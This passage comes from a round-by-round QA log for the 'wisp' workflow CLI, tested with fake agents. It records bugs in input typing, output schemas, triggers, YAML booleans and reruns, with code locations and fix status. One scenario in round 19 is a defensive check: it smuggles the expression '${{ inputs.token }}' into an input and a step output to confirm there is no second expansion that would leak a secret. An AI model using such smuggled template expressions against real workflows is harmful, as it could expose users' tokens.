| 12 | One file of a fan-out fails: `fr` foreach over 3 files, all fail their output; fix; `workflows edit <run> --retry 'fix[2]'` | PASS: one agent run, `✓ fix[2]`, the others stay `✗`, `sum` skipped |
| 13 | Config as inputs: `cfg: { type: object, default: { region: eu } }`, `ids: { type: array, items: { type: integer } }`; `cfg='{"region":"ap"}'`, `cfg=@cfg.json`, `cfg=us`, `ids=x,y` | inline JSON PASS (`region=ap`), `cfg=us` refused. **FAIL**: `cfg=@cfg.json` refused (`input cfg is a object, not "{\"region\":\"us\"}"`); `ids=x,y` passes `items: integer` (finding 6) |

### Status (fix/wf-r19)

| Finding | Status |
|---|---|
| 1 numbers as text became floats; `integer` took fractions (regression of #1199) | fixed: whole numbers stay whole, `integer` refuses `7.5`; verified (`NUM 1234`) |
| 2 `output[0].item.path` passes validate | fixed: one run gives `.matrix` (its item), `.state`, `.output` |
| 5 `trigger fire` prints failed and exits 0 | fixed: exit 1 |
| 6 an object input from `@file` refused | fixed: a JSON file is its JSON; verified |
| 3, 4, rest of 6 | open (apply while a run goes; trigger inputs; list `items` type) |

### Findings (round 18)

1. **bug, medium** (regression from R17 #2's fix): a number typed as text becomes a float in prompts, and `integer` takes
   fractions.
   - `g/num.yml` (`n: { type: integer, default: 2 }`, `pr: { type: number, required: true }`): `x run num --formula
     ../g/num.yml pr=1234 --wait` → the agent got `NUMA n=2 r=0.5 pr=1234.0`; `n=8` → `NUMBIG 8.0`; applied `gin` with
     `n=7` → `GIN 6 7.0`; MCP `workflows_run gin {n: "7"}` → `GIN 5 7.0`, `{n: "1e3"}` → `1000.0` (`{n: 7}` as JSON →
     `7`, defaults → `2`). The lead's inline spec with `n: "4"` → `n=4.0`. `n=7.5` for `type: integer` runs (`NUMBIG 7.5`);
     MCP `n: 7.5` too.
   - Expected: `7` stays `7` (an integer when it parses as one), `integer` refuses `7.5` (`input n is a whole number, not
     7.5`). Code: `Run::new`'s conversion `t.trim().parse::<f64>()` → `json!(n)` (`plugins/workflows/core/src/lib.rs:464`,
     added by #1199); the type check `"number" | "integer" => …parse::<f64>()` (`plugins/workflows/host/src/run.rs:837`).
2. **UX gap, low–medium**: reading a fan-out run's item as `.item` passes validate and gives nothing.
   - `g/fo.yml`: `sum` prompt `first=${{ tasks.fix.output[0].item.path }}` → validate ✓, the agent got `FOSUM first=`.
     The item is at `tasks.fix.output[0].matrix.item.path` (said only in the MCP tool's description); `.outptu` / `.status`
     on a step are refused (`reads nothing: a step gives …`), but an element's unknown key isn't.
   - Expected: validate refuses `tasks.fix.output[N].<x>` unless `x` is `matrix`, `state` or `output` (`a run of fix gives
     .matrix (its item at .matrix.item), .state, .output`), or each element carries `item`/`index` beside `matrix`. Code:
     the read check beside R15 #5's (`plugins/workflows/core/src/lib.rs:237`); elements built at `lib.rs:535`.
3. **UX gap, low**: `apply` changes a workflow while a run of it is going and says nothing.
   - `run long -d` (`a` gated), change `b`'s prompt `LONGB2` → `LONGB3`, `plan` (`tasks/b/prompt: "LONGB2" → "LONGB3"`),
     `apply --yes` (`✓ applied 1 change`), release `a` → `b` got `LONGB2`.
   - Expected: keeping the run's spec is right, but plan/apply say it: `1 run of long is going and keeps its steps (wisp
     workflows edit <id> --change '{"b":{…}}' changes a step that hasn't started)`. Code: the workflow kind's apply notes
     (`plugins/workflows/host/src/lib.rs`), the runs list in `run.rs`.
4. **bug, medium**: a trigger can start a workflow whose required input it can never give; validate passes and it fails
   every time.
   - `g/tr.yml`: `tw: { inputs: { pull: { required: true } } }`, `triggers: { t1: { on: schedule, cron: "every day at
     9", workflow: tw } }` → `validate` ✓ 2 resources, `apply` ✓; `trigger fire t1` → `failed: tw needs pull=…`; `trigger
     log t1` → `didn't start: tw needs pull=…`. A trigger has no way to give inputs: `inputs: { pull: 4 }` → `unknown
     field` (only `event` is passed, `plugins/automations/host/src/engine.rs:886`).
   - Expected: validate refuses `t1` (`triggers.t1: tw needs pull, which a trigger doesn't give: give it a default, or
     inputs: { pull: … }`), and a trigger takes `inputs:` (values or `${{ event.… }}`), checked against the workflow's
     declarations. Code: the trigger's workflow check (it already says `no workflow named tww: did you mean tw?`).
5. **bug, low–medium**: `wisp trigger fire` exits 0 when the trigger fails to start.
   - `x trigger fire t1` → `failed: tw needs pull=…`, `[exit=0]` (`fire nosuch` → exit 1). A script or CI step that fires a
     trigger to test it passes.
   - Expected: exit 1 on `failed`. Code: the `trigger fire` CLI rendering in `crates/wisp` (the automations plugin's
     `trigger.fire` result).
6. **bug, low–medium**: an object input from a file is refused, and a list's `items` type isn't checked.
   - `g/obj.yml` `cfg: { type: object }`: `cfg='{"region":"ap"}'` works; `cfg=@cfg.json` (valid JSON, with or without a
     trailing newline) → `input cfg is a object, not "{\"region\":\"us\"}"`, exit 1 (the core converts text to arrays, booleans and numbers only). `ids: { type: array, items: { type: integer } }` with `ids=x,y` runs (`ids=x,y`).
   - Expected: a declared `object` given as text (inline, `@file`, MCP) is parsed as JSON; `items: { type }`
     checked as for outputs (`ids is a list of whole numbers`), or refused by validate if it isn't read. Code:
     `input_value` returns the file's text before the JSON parse (`crates/wisp/src/tasks_cli.rs:768`); `Run::new`'s
     conversion handles array/boolean/number only (`plugins/workflows/core/src/lib.rs:457`); the type check
     (`plugins/workflows/host/src/run.rs:834`).

## Round 19 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 230922a9, copied to `/tmp/wf19/bin/wisp`, port 4961, `HOME=/tmp/wf19/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf19/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf19/gate`. Repo `/tmp/wf19/repo` (round 18's `.wisp/wisp.yml`, applied, plus
`after` and triggers `chain`, `fbuild`, `plainp`), formulas in `/tmp/wf19/g/*.yml`. User MCP: `/tmp/wf19/mcp.py`; lead agent
MCP: `/tmp/wf19/hmcp.py` with a gated task's headers. `x` = the wrapper (cwd `/tmp/wf19/repo`) plus `[exit=N]`; `p NEEDLE`
prints the prompts the fake agents got.

### Regression check

| Earlier finding | Now |
|---|---|
| R18 #1 numbers as text became floats; `integer` took `7.5` | holds: `pr=1234 n=8` → `NUMA n=8 r=0.5 pr=1234`, `NUMBIG 8`; `n=7.5` → `input n is a integer, not "7.5"`, exit 1; MCP `gin {n: "7"}` → `GIN 12 7` |
| R18 #2 `tasks.fix.output[0].item.path` passes validate | **not fixed** (finding 1): `g/fo_bad.yml` → `✓ 1 resource`; the run gives `FOSUM first=` |
| R18 #5 `trigger fire` exit code | holds: `failed: tw needs pull=…`, exit 1 |
| R18 #6 object input from `@file` | holds: `cfg=@cfg.json` → `OBA region=us` |
| R17 #1, #3, #5, #6 | hold: `steps:`+`output:` → `MPB ok=true`; `pull=@nope.txt` exit 2, `files=@files.txt` two items; `effort: ultra` and `pr: number` refused with the fix |

Still open and seen again (not re-reported): R18 #4 (a trigger can't give a workflow inputs), R18 #6's second half (`ids=x,y`
for `items: { type: integer }` runs), R17 #8 (YAML wording: a duplicate key says `set DuplicateKeyPolicy in Options if
acceptable`), R10 #5 (CLI doesn't list a workflow's inputs; MCP `workflows_list` does).

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | Security-minded user: an input `title='fix ${{ inputs.token }} now'` and a step output `note: "x ${{ inputs.token }} y"` read by the next step | PASS: both reach prompts literally (`INJA title=fix ${{ inputs.token }} now`, `INJB said=x ${{ inputs.token }} y`), no second expansion |
| 2 | Planner step answering a bare list: `list` `output: { type: array, items: { type: string } }`, `each` foreach `${{ tasks.list.output }}`, `sum` reads `output[1]`; then the agent answers an object | list PASS (`ARREACH a.ts`, `ARREACH b.ts`, `ARRSUM n=b.ts`). **FAIL**: the object answer passes `list` (`✓ list files: 1 items`); only `each` fails, `gave an object, not a list` (finding 3) |
| 3 | Judge giving a bare verdict: `output: { type: string, enum: [yes, no] }`, `b` `if: tasks.a.output == 'yes'`; answers `"yes"`, `"maybe"`, `42` | `yes` PASS. **FAIL**: `maybe` and `42` pass (`✓ a maybe`), `b` skipped, run `done`, exit 0 (finding 3) |
| 4 | Platform engineer declaring inputs JSON-Schema style: `ids: { type: array, items: { type: integer }, default: [] }`, `tags: { …, items, required: true }`, `env: { type: string, enum: [a, b], default: a }`, `n: { type: integer, minimum: 1, default: 2 }` | **FAIL**: validate ✓; run with nothing given → `ids={"default":[],"items":…}`, `tags={"items":…,"required":true,…}`, `env={"default":"a","enum":["a","b"],…}`; `tags` never asked; `env=zzz n=-5` run (finding 2) |
| 5 | Lead agent over `/api/mcp`: inline spec `jobs: { type: array, items: { type: object }, required: true }`, foreach `item.file`; once without `jobs`, once with two objects | with: PASS (`LEADJOB2 a.rs`, `b.rs`). **FAIL** without: the run starts and fails `foreach: … gave an object`; `inputs` shows the declaration as the value (finding 2) |
| 6 | CI script reading outputs: `run en --wait --json`, `workflows status <run> --json` | PASS: `steps[].out` holds `verdict`/`score`; exit 0 |
| 7 | Fix and rerun: `rr` fails (`b` lacks `ok`), fix `b`'s prompt, `apply`, `rerun <run>`, then `rerun <run> --from latest`, then `run rr` | **GAP**: `rerun` runs the old prompt (`RRB`) and says only `(the workflow again)`; `--from latest` explains it (`reruns as it ran … for the workflow as it is now, wisp run rr`) (finding 6) |
| 8 | Naming workflows: `ls`, `status`, `Deploy`, `"my flow"`, `--help` | PASS: `run ls`/`run Deploy` run, `deploy` → did-you-mean, `my flow` refused. **bug**: `--help` passes validate and can't be run (finding 7) |
| 9 | Split config: `.wisp/extra.wisp.yml` declares `tiny` again | PASS: `workflow.tiny is declared twice: extra.wisp.yml:3 and wisp.yml:30` |
| 10 | Chain workflows: run `after` when `newest` ends, `on: task.finished` then `on: workflow.ended` with `if: event.payload.workflow == 'newest' && …state == 'done'` | `workflow.ended` PASS (fires once, its own end skipped). **GAP**: `task.finished` fires per step (`title: newest · a`, no run or workflow); `workflow.ended`'s payload has no outputs or inputs (finding 5) |
| 11 | Bounded fan-out: `concurrency: 1`, foreach over `files=a,b,c` (gated) plus another step | PASS: one prompt at a time (`gate cg0 CONC a` alone), then all done |
| 12 | Factory from a trigger in the repo: `fbuild { on: manual, factory: gfac, prompt }`, `plainp { on: manual, prompt }`, then `project: .` | **FAIL**: validate/apply ✓; `trigger fire` → `failed: Not a project folder: (none) … needs spec.project`, exit 1; `project: .` passes validate, fails `no project named .`; only an absolute path works (finding 4) |
| 13 | GitHub Actions habit: bare `if: inputs.dry == false`, `if: tasks.a.state == 'failed'` | PASS: evaluated as expressions; `dry=false` runs `ship`, `dry=nope` refused |

### Status (fix/wf-r20)

| Finding | Status |
|---|---|
| 1 `output[0].item.path` (R18 #2 bracket form) | fixed: brackets read as dots before the check |
| 2 inputs declared with `items`, `enum`, `minimum`… became defaults | fixed: read as declarations; `required`, `enum`, `minimum`/`maximum` enforced |
| 3 an output's top-level `type`/`enum`/`items` unchecked | fixed |
| 7 a workflow named `--help` | fixed: a name can't start with `-` |
| 4, 5, 6 | open (prompt/factory triggers need an absolute project; chaining payloads; rerun after apply wording) |

### Findings (round 19)

1. **bug, medium** (R18 #2's fix doesn't hold): `tasks.fix.output[0].item.path` still passes validate and reads empty.
   - `g/fo_bad.yml` (round 18's `fo.yml` with `.matrix.item.path` → `.item.path`): `x validate -f ../g/fo_bad.yml` →
     `✓ 1 resource`; the run gives `FOSUM first= revs=codex all=b.py`.
   - Cause: `undeclared` (`plugins/workflows/core/src/lib.rs:224`) returns early unless the third dotted part is exactly
     `output`; with the reported bracket form it's `output[0]`, so the new `.matrix/.state/.output` check never runs.
     Expected: `one run of fix gives .matrix (its item: .matrix.item), .state and .output, not .item`. A test with the
     bracket form would have caught it.
2. **bug, high**: an input declared with any JSON-Schema key wisp doesn't list (`items`, `enum`, `minimum`, `title`, …) is
   a literal object default: the declaration reaches prompts as JSON, `required: true` is ignored, validate passes.
   - `g/it.yml`/`g/it2.yml`: `x run it2 --formula ../g/it2.yml --wait` (nothing given) → `IT2A tags={"items":{"type":"string"},"required":true,"type":"array"} env={"default":"a","enum":["a","b"],"type":"string"} n={"default":2,"minimum":1,"type":"integer"}`, exit 0;
     `env=zzz n=-5 tags=x` runs. Lead agent's inline spec with `jobs: { type: array, items: {…}, required: true }` and no
     `jobs` starts, then fails `foreach: ${{ inputs.jobs }} gave an object`. `items:` is what anyone writing a typed list
     (and round 18's own scenario 13) writes.
   - Expected: `items`, `enum`, `minimum`/`maximum` are declaration keys and are checked (`input n is at least 1`, `env is
     one of a, b`), or validate refuses an unknown key in a declaration (`inputs.env: enum isn't a key wisp reads; use
     type: choice, options: [a, b]`). Never a declaration taken as a value. Code: `is_declaration`
     (`plugins/workflows/core/src/lib.rs:1093`, keys `required|default|description|type|options`); the check in
     `check_inputs` (`plugins/workflows/host/src/run.rs:822`).
3. **bug, medium**: an output schema's top-level `type`, `enum` and `items` aren't checked; only an object's properties are.
   - `g/str.yml` `output: { type: string, enum: [yes, no] }`: answers `"maybe"` and `42` → `✓ a maybe`, run `done`,
     exit 0, no retry. `g/arr.yml` `output: { type: array, items: { type: string } }`: an object answer → `✓ list files: 1
     items`; the failure lands on the next step (`each: … gave an object, not a list`), where `retries` on `list` can't help.
   - Expected: `✗ a its output is one of yes, no, not maybe` / `its output is a list, not an object` on the step that gave
     it (so its `retries` apply). Code: `missing_output`/`flat_missing` (`plugins/workflows/core/src/lib.rs:970`) check
     `required` and `properties` only.
4. **bug, medium**: a `prompt:` (or `factory:`) trigger declared in a repo's `.wisp/` can't run without an absolute
   `project:`, and validate passes it.
   - `fbuild: { on: manual, factory: gfac, prompt: "FTRIG …" }` → validate ✓ (it does check `gfacc` → did-you-mean),
     apply ✓, `x trigger fire fbuild` → `failed: Not a project folder: (none). Trigger fbuild starts a task, so it needs
     spec.project, the folder it runs in`, exit 1 (every scheduled fire would fail the same way). `project: .` → validate
     ✓, fire → `no project named .: no projects are declared`. Only `project: /tmp/wf19/repo` works, which a teammate's
     checkout doesn't share. `workflow:` triggers in the same file run in the repo.
   - Expected: a trigger declared in a repo's `.wisp/` runs in that repo unless it says otherwise (as workflow triggers
     do), relative paths resolve against it; else validate refuses (`triggers.fbuild: needs project:`). The message
     shouldn't name `spec.project`. Code: `plugins/automations/host/src/engine.rs:812`.
5. **missing feature, low–medium**: chaining workflows gives the next one nothing to work with.
   - `chain: { on: workflow.ended, workflow: after, if: … }` works, but `after` gets `payload: {costUsd, done, run,
     sessionId, state, total, workflow}`: no inputs, no step outputs (`review`'s verdict can't reach `ship`). `on:
     task.finished` fires for every workflow step's task (`title: newest · a`) with no run or workflow in its payload.
   - Expected: `workflow.ended` carries the run's inputs and each step's output (or `outputs:` the workflow declares), and
     step tasks' `task.finished` carry `workflow`/`run`/`step` so a trigger can tell them apart. Code: `WorkflowEnded`
     (`plugins/workflows/api/src/lib.rs:241`), emitted at `plugins/workflows/host/src/run.rs:781`.
6. **UX gap, low**: `rerun` of a run after the workflow was fixed and re-applied runs the old steps without saying so.
   - `rr` fails; change `b`'s prompt to `RRB fixed: answer ok`; `apply`; `x rerun <run> --wait` → `b` got `RRB` again,
     output `(the workflow again)`. Only `rerun <run> --from latest` explains (`reruns as it ran … wisp run rr`).
   - Expected: when the applied workflow differs from the run's, `rerun` says it: `rr changed since this run: this reruns
     it as it ran; wisp run rr runs the new one`. Code: the workflow rerun path in `crates/wisp` (`rerun`) beside the
     `--from latest` message.
7. **bug, low**: a workflow named `--help` (any leading `-`) passes validate and apply, and can't be run (`wisp run --help`
   is help).
   - `g/names.yml`: validate refuses only `my flow`. Expected: `a workflow's name starts with a letter or digit`. Code:
     the name check that refuses spaces (workflows validate).

## Round 20 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 328bef74, copied to `/tmp/wf20/bin/wisp`, port 4960, `HOME=/tmp/wf20/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf20/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf20/gate`. Repo `/tmp/wf20/repo` (`.wisp/wisp.yml` with `base`, `long`, factory
`bld`; `.wisp/extra.wisp.yml` with `sub`), formulas in `/tmp/wf20/g/*.yml`. User MCP: `/tmp/wf20/mcp.py`; lead agent MCP:
`/tmp/wf20/hmcp.py` with a gated task's headers. `x` = the wrapper (cwd `/tmp/wf20/repo`) plus `[exit=N]`; `p NEEDLE` prints
the prompts the fake agents got.

### Regression check

| Earlier finding | Now |
|---|---|
| R19 #1 `output[0].item.path` at validate | holds: `g/fo_bad.yml` → `one run of fix gives .matrix (its item: .matrix.item), .state and .output, not .item`, exit 1 |
| R19 #2 JSON-Schema input declarations | holds for the listed words: `n=0`/`n=6` → `input n is within 1…5`, `env=stage` → `one of dev, prod`, `dry=yes` refused, defaults fill (`BASEA n=2 env=dev ids=[] dry=true`); MCP `{n: 7}` refused. **Incomplete**: any other JSON-Schema word (`properties`, `pattern`, `minItems`) or a typo turns the declaration back into its default (finding 2) |
| R19 #3 whole-output `type`/`enum`/`items` | holds: `{"a":1}` for `type: array` → `✗ list its output needs it as a list`; `["a.ts",3]` → `a list of texts`; `42` for `type: string` refused. **But** `enum: [yes, no]` now refuses `"yes"` (finding 1) |
| R19 #7 a name starting with `-` | holds: `--help` refused (its message still says `letters, digits, - _ and .`, which `--help` is) |
| R18 #1, R17 #5, R16 #5, #6, #8, R15 #3 | hold: `n=2.0`/`7.5` refused for `integer`; `effort: ultra` refused; empty foreach `gave no items`; `env=qa` → `one of dev, staging`; `issue=@issue.txt` → its text; matrix `exclude` leaves `codex/high` out |

Still open and seen again (not re-reported): R18 #6's second half, on MCP too (`ids: [1, "x"]` for `items: { type: integer }`
runs, `ids=x,y` on the CLI), R15 #3's note (`matrix: { os: "${{ inputs.oses }}" }` → `should be array` plus serde's
`expected a sequence`), R2 #13 (`factory:` on a step is an unknown field), R19 #6 (an in-flight run keeps the old steps after
`apply`, not said), R10 #5.

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | Platform engineer, JSON-Schema inputs on the CLI: `base` (`n` integer 1…5, `env` enum, `ids` array of integers, `dry` boolean), every slip | PASS (see regression), `--n=3`, `-i n=3`, `n = 3` refused with the form to use |
| 2 | Same inputs over `wisp mcp` (`workflows_run`): `n: 7`, `n: "3"`, `dry: "false"`, unknown `nn` | PASS: range/unknown refused, strings coerced |
| 3 | Reviewer gate with a yes/no verdict: `output: { type: string, enum: [yes, no] }`, inputs `ok: { enum: [yes, no], default: no }`, `mode: { enum: [on, off] }` | **FAIL**: the agent's `"yes"` fails the step (`needs it as one of true, false`); `ok=yes` → `input ok is one of true, false, not "yes"`; `default: "yes"` refused at validate (finding 1) |
| 4 | Planner with a nested contract: `files[]` of `{path, kind enum}` + `risk` 0…10; answers with a bad `kind`, `risk: 11`, `risk: "1"`, a missing `kind`, a string item, `files: []` | PASS: each refused on `plan` with its path (`files[1].kind as one of add, edit, delete`); `[]` → `fix … gave no items`, done. Nit: `risk within its minimum and maximum` doesn't name 0…10; `files[1].it as an object`. `minItems` refused at validate |
| 5 | Judge with `retries: 1` answering out of range | PASS: 2 tries; the second prompt has the schema and `(Your last try didn't do: … score within its minimum and maximum (it gave {"score":42}))` |
| 6 | CI matrix: `matrix: { os: [linux, mac], node: [20, 22] }`, `sum` reads `output[3].matrix.os`, `output[0].output.ok` | PASS: 4 runs, `MXSUM n=mac ok=true`; from an input still refused (open, R15 #3) |
| 7 | Watch, stop, fix: run gated `long` (no `--wait`), `workflows status <run>`, `status long`, `wait --timeout 3`, `stop`, `status --json`, `wait`, `rerun`, `workflows edit <run> --retry b` | `stop`/`wait` PASS (`✗ b stopped`, exit 1; timeout 124; `status long` points to `ls --workflow long`). **FAIL**: after `--retry b`, `c` stays `skipped` and the run ends `done`, exit 0 (finding 3); a stopped run's status says `done 3` of 3 (finding 4). `edit <run> retry=b` misleads (finding 7) |
| 8 | Change and re-apply: change `c`'s prompt, delete `base` from the file, `plan`, `apply`; re-apply while a run is in flight | PASS: `tasks/c/prompt: "LONGC" → "LONGC2"`, `--prune removes them (workflow/base)`; the in-flight run keeps its steps (`LONGC3`) |
| 9 | Factory: `"make add right" --factory bld --wait`; a workflow step `factory: bld` | `--wait` PASS (`▦ bld: ✓ build · ✓ review`, exit 0); step `factory:` still unknown (open, R2 #13) |
| 10 | Lead agent over `/api/mcp`, inline spec with `files` (array, required), `mode` enum, `max` integer ≥ 1: `mode: medium`, `max: 0`, `max: "3"`, `max: 2.5`, `files: "a.ts,b.ts"` | PASS: refused with the reason; `"a.ts,b.ts"` splits (`HLEAD2 a.ts`, `b.ts`) |
| 11 | Schedules: `cron: "0 9 * * 1-5"`, `*/15`, `every weekday at 9am`, `0 25 * * *`, `every: 1h`, workflow typo | PASS: `Bad hour field: 25`, `nightlyy` → did-you-mean; `trigger test t3` → `next run, Wed 2026-12-02 09:00`. Nit: `every: 1h` → `should be integer` + serde's `expected u32`, no unit |
| 12 | Export round trip: `export workflows` → `validate -f` the file; a workflow with `enum: ["yes", "no", "on"]` | PASS: validates; the export quotes `"yes"`, `"no"`, `"on"` and `"n"` (it knows YAML 1.1 booleans; the parser doesn't, finding 1) |
| 13 | Monorepo: `.wisp/extra.wisp.yml` `sub` with `project: svc/api` (workflow level), `project: ./svc` (step) | **FAIL**: `./svc` refused at validate; `svc/api` passes validate and apply (plan: `runs agents in svc/api`), every run fails `Not a project folder: svc/api isn't a full path to a folder` (finding 5) |
| 14 | Object and list inputs typed inline: `cfg: { type: object, required: true, properties: { region: … } }`, `cfg='{"region":"eu"}'`, `ids='[1,2]'`, `${{ inputs.ids[0] }}`; then typos `requried: true`, `defualt: dev`; `pattern:`, `minItems:` | inline JSON PASS (`JS region=eu ids=[1,2] first=1`). **FAIL**: `inputs.ids[0]` refused (finding 6); `cfg` with `properties` is never required nor typed: no `cfg` runs with the declaration as its value (finding 2); same for `pattern`, `minItems`, typos |
| 15 | GitHub Actions habits in expressions: `input.n`, `tasks.a.outputs.x`, `needs.a.outputs.x`, `steps.a.output.x`, `tasks.a.result`, `env.HOME`, `github.sha` | PASS: each refused with what can be read |

### Status (fix/wf-r21)

| Finding | Status |
|---|---|
| 1 bare `yes`/`no`/`on`/`off` read as booleans | fixed: formulas are read with YAML 1.2 booleans (`true`/`false` only) |
| 2 a declaration with another JSON-Schema word or a typo became its default | fixed: any of its own words makes it a declaration; `validate` names the words it doesn't read, with a did-you-mean |
| 3 a retry in a stopped run left later steps skipped and ended done | fixed: they start again; a step the stop left out keeps the run from done |
| 5 `project: svc/api` passes validate | fixed: a relative path is said |
| 6 `inputs.ids[0]` refused | fixed |
| 7 `edit <run> retry=b` | fixed: points at `--retry b` |
| 4 | open (`status` counts ended steps as done) |

### Findings (round 20)

1. **bug, medium–high**: YAML 1.1 booleans: `yes`/`no`/`on`/`off` written bare in a formula become `true`/`false`, so a
   yes/no verdict can't pass and a yes/no input can't be given.
   - `g/str.yml` (round 19's, `output: { type: string, enum: [yes, no] }`): the agent answers `"yes"` →
     `✗ a its output needs it as one of true, false (it gave "yes")`, run failed, exit 1 (round 19 passed only because
     the enum wasn't checked). `g/yn.yml` inputs `ok: { enum: [yes, no], default: no }`, `mode: { enum: [on, off],
     default: on }`: `run yn --formula … ok=yes` → `input ok is one of true, false, not "yes"`; `mode=off` likewise;
     `{ type: string, enum: [yes, no], default: "yes" }` → validate `its default "yes" isn't one of its options`.
   - `export workflows` already quotes `"yes"`, `"no"`, `"on"`, `"n"` when it writes YAML; only the reader is 1.1.
   - Expected: read YAML 1.2 core booleans (`true`/`false` only), or at least keep `yes`/`no`/`on`/`off` as text
     inside `enum`/`options`/`default` of a `type: string` (or untyped) declaration, and in an output schema's `enum`.
     Code: `serde_saphyr::from_multiple` with default options (`plugins/resources/core/src/formula.rs:69`).
2. **bug, high**: an input declaration with any JSON-Schema word outside wisp's list (or a typo) isn't read as a
   declaration: it becomes the input's default value, `required` is ignored, the type isn't checked, prompts get JSON.
   Validate says ✓.
   - `g/js.yml` `cfg: { type: object, required: true, properties: { region: { type: string } } }`: `run js` with no
     `cfg` → runs, `inputs` shows `cfg: {"properties":…,"required":true,"type":"object"}`; `cfg=region=eu`, `cfg=42`,
     `cfg=[1]` all run (CLI and MCP; MCP refuses a string only when the declaration has no `properties`).
   - `g/pat.yml` `branch: { type: string, pattern: "^feat/", required: true }`, `tags: { …, minItems: 1 }` → prompt
     `PAT {"pattern":"^feat/","required":true,"type":"string"} {"items":…,"minItems":1,"type":"array"}`.
   - `g/typo.yml` `pr: { type: integer, requried: true }`, `env: { type: string, defualt: dev }` → validate ✓, run with
     nothing → `TYPO pr={"requried":true,"type":"integer"} env={"defualt":"dev","type":"string"}`; `pr=abc` runs.
   - Expected: an object with `type` (or `required`/`default`/`enum`…) is a declaration; a word wisp doesn't check is
     refused at validate as output schemas do (`minItems isn't something wisp checks (…)`), with did-you-mean for
     `requried`/`defualt`; `properties` of an object input checked like an output's. Code: `is_declaration`
     (`plugins/workflows/core/src/lib.rs:1109`) needs *every* key in its 11 words.
3. **bug, medium**: retrying a step of a stopped run leaves the steps after it skipped, and the run ends `done`, exit 0.
   - `long` (`a → b → c`, gated): `run long`, release `a`, `stop <run>` while `b` runs → `✗ b stopped`, `– c the run was
     stopped`. `workflows edit <run> --retry b` → `Done: retrying b`; `wait <run>` → `✓ a`, `✓ b`, `– c the run was
     stopped`, `done`, exit 0; `status`: `state done`, `c skipped`. `c` never ran.
   - Expected: retrying a stopped run's step reruns what the stop skipped after it (as a failure's skips are), or the run
     doesn't end `done` while a required step was skipped. Code: `workflows.edit` retry
     (`plugins/workflows/host/src/edit.rs`), likely reopening only the steps a failure skipped.
4. **bug, low–medium**: `workflows status` (and `--json`, `run --wait --json`) counts failed and skipped steps as `done`.
   - The stopped `long` run (only `a` finished) → `done 3`, `total 3`, `"done": 3`. A script checking `done == total`
     thinks it all ran. `workflow.ended`'s payload counts only finished steps (`done: 1`), so the two disagree.
   - Expected: `done` is steps that finished; ended-but-not-done steps are their own count (`failed`, `skipped`) or
     the field is named `ended`. Code: `plugins/workflows/host/src/run.rs:267` (Done | Failed | Skipped) vs `:771`.
5. **bug, medium**: a relative workflow `project:` without `./` passes validate and apply, then every run fails.
   - `.wisp/extra.wisp.yml` `sub: { project: svc/api, tasks: { a: … } }` → validate ✓, plan `! adds the workflow sub: its
     steps run agents in svc/api (a)`, apply ✓; `run sub --wait` → `✗ Not a project folder: svc/api isn't a full path to
     a folder`, exit 1. A step's `project: ./svc` is refused at validate (`is relative: name a project, or its whole
     path`); `svc/api` slips past both checks.
   - Expected: in a repo's `.wisp/`, a relative path resolves against the repo (a monorepo's `svc/api`); else validate
     refuses anything not absolute and not a declared project's name. Code: the `./`/`../` prefix checks at
     `plugins/workflows/core/src/lib.rs:76` and `:323`.
6. **bug, low**: `${{ inputs.ids[0] }}` is refused at validate, `` `inputs.ids[0]` names no input ``, though `ids` is
   declared; `${{ inputs.ids.0 }}` works (`first=1`) and `tasks.x.output[0]` works (R19 #1 read brackets for `tasks.` only).
   - Expected: brackets read as dots for `inputs.` (and `item[0]`, `matrix.`) too. Code: the `inputs` path check in
     `check` (`plugins/workflows/core/src/lib.rs:127`).
7. **UX gap, low**: `wisp workflows edit <run> retry=b` (the `name=value` form `run` takes) → `✗ no workflow run
   <run> retry=b here to change (wisp workflows status <task> lists a task's runs)`, exit 4: it says the run doesn't
   exist. Expected: `edit takes --retry b (not retry=b)`. Code: the `workflows edit` argument join in `crates/wisp`.

## Round 21 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 9a3682c4, copied to `/tmp/wf21/bin/wisp`, port 4959, `HOME=/tmp/wf21/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf21/block.json`
(rewritten before each run: the output every step gives), `FAKE_GATE=/tmp/wf21/gate`. Repo `/tmp/wf21/repo` (`.wisp/wisp.yml`
with `long`, `fx`, `rel`, factories `bld`/`rej`, trigger `cut`; `.wisp/extra.wisp.yml` `sub`; `.wisp/pf.wisp.yml`), formulas in
`/tmp/wf21/g/*.yml`, YAML slips in `/tmp/wf21/s/*.yml`. User MCP `/tmp/wf21/mcp.py`; lead agent MCP `/tmp/wf21/hmcp.py` with a
gated task's headers. `x` = the wrapper (cwd `/tmp/wf21/repo`) plus `[exit=N]`; `p NEEDLE` prints the prompts the agents got.

### Regression check

| Earlier finding | Now |
|---|---|
| R20 #1 YAML 1.1 booleans | holds: `str` (`enum: [yes, no]`) with the agent's `"yes"` → `✓ a yes`, `b` ran (`STRB yes`); `yn ok=yes mode=off` → `YNA ok=yes mode=off`; defaults → `ok=no mode=on`; `q ok=on` → `Q on` |
| R20 #2 a declaration with other JSON-Schema words or typos | holds: `requried`/`defualt` → `isn't something wisp reads (did you mean required?)`; `pattern`, `minItems` named, exit 1. Note: an object input's `properties` is refused the same way (`js` can't run), though output schemas read `properties` (finding 6) |
| R20 #3 retry in a stopped run | holds: `long` stopped during `b`, `edit --retry b`, release → `✓ a ✓ b ✓ c done` |
| R20 #5 `project: svc/api` | holds: validate/plan/apply refuse `is relative: name a project, or its whole path` |
| R20 #6 `inputs.ids[0]` | holds: `BR first=4 second=5` |
| R20 #7 `edit <run> retry=b` | holds: `takes its changes as flags: --retry b`, exit 1 |
